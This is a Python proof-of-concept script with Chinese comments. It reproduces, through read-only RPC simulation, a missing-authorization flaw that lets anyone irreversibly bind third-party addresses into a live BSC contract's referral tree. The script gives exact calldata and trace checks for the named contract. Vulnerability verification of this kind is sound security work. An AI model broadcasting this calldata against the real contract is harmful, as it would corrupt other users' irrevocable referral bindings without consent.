# BSC star 合约 bindReferral 零授权复现
# 目标：0xe5832746125FF2775e8f2443044909eA349389CD（star，代理）
# 前置：pip install eth-utils；仅只读 eth_call / debug_traceCall，不广播交易

import json, urllib.request
from eth_utils import keccak

RPC_CALL  = "https://bsc-rpc.publicnode.com"
RPC_TRACE = "https://bsc.drpc.org"          # debug_traceCall 需要支持 debug 的节点
STAR      = "0xe5832746125FF2775e8f2443044909eA349389CD"

FROM      = "0x33C719f918a8Ab16C6A8d26bb20769486B29Ea3c"  # 完全未绑定的普通地址
REFERRAL  = "0x4c5f81779185d39e4f1372eb8cbfae404be67ed7"  # 已绑定用户 A
TARGET    = "0x000000000000000000000000000000000000dEaD"  # 第三方、当前未绑定

def sel(sig: str) -> str:
    return "0x" + keccak(text=sig)[:4].hex()

def enc_addr(a: str) -> str:
    return a.lower().replace("0x", "").rjust(64, "0")

BIND_REFERRAL = sel("bindReferral(address,address)")   # 0x7a9a433c
IS_BIND       = sel("isBindReferral(address)")

def rpc(url, method, params):
    body = json.dumps({"jsonrpc": "2.0", "id": 1, "method": method, "params": params}).encode()
    req = urllib.request.Request(url, data=body, headers={"Content-Type": "application/json"})
    return json.load(urllib.request.urlopen(req, timeout=30))

def eth_call(data, frm=FROM, url=RPC_CALL):
    return rpc(url, "eth_call", [{"from": frm, "to": STAR, "data": data}, "latest"])

# 0) 基线：确认调用者与 _referral 的绑定状态
print("from  isBind:", eth_call(IS_BIND + enc_addr(FROM)))
print("A     isBind:", eth_call(IS_BIND + enc_addr(REFERRAL)))
# 期望：from -> 0x0（未绑定）；A -> 0x1（已绑定）

# 1) 未绑定调用者替第三方入树（核心验证）
data = BIND_REFERRAL + enc_addr(REFERRAL) + enc_addr(TARGET)
resp = eth_call(data)
print(json.dumps(resp, indent=2))
# 成立判据：{"result":"0x"}，无 error 字段

# 2) 证明写入是真实持久化状态（非空调用）
delta = rpc(RPC_TRACE, "debug_traceCall", [
    {"from": FROM, "to": STAR, "data": data},
    "latest",
    {"tracer": "prestateTracer", "tracerConfig": {"diffMode": True}},
])
post = delta["result"].get("post", {})
for k, v in post.items():
    if k == "storage":
        for slot, val in v.items():
            print("SSTORE", slot, "=", val)
# 期望出现：belongTo[TARGET]=REFERRAL（0x9d201c47…76c1 = 0x4c5f81…7ed7）
#           joinTime 时间戳槽、refferals[REFERRAL] 数组 push、joinedAddress.push、
#           teamTotalCount 沿父链 ++（0x6a0 -> 0x6a1）

# ─── 对照实验（证明前提条件与授权缺口）─────────────────────────
# A) 未绑定的 _referral：eth_call bindReferral(NEW_ADDR, TARGET)
#    -> JSON-RPC error: revert "referral must  binded"
# B) 已绑定的 _user：eth_call bindReferral(REFERRAL, REFERRAL)
#    -> JSON-RPC error: revert "user is binded"
# C) from 换成已绑定/未绑定都不影响 A 的结果 -> 说明无 msg.sender 校验
# D) 枚举 dispatch / 合约 ABI 无 unbind 类 selector -> 绑定不可撤销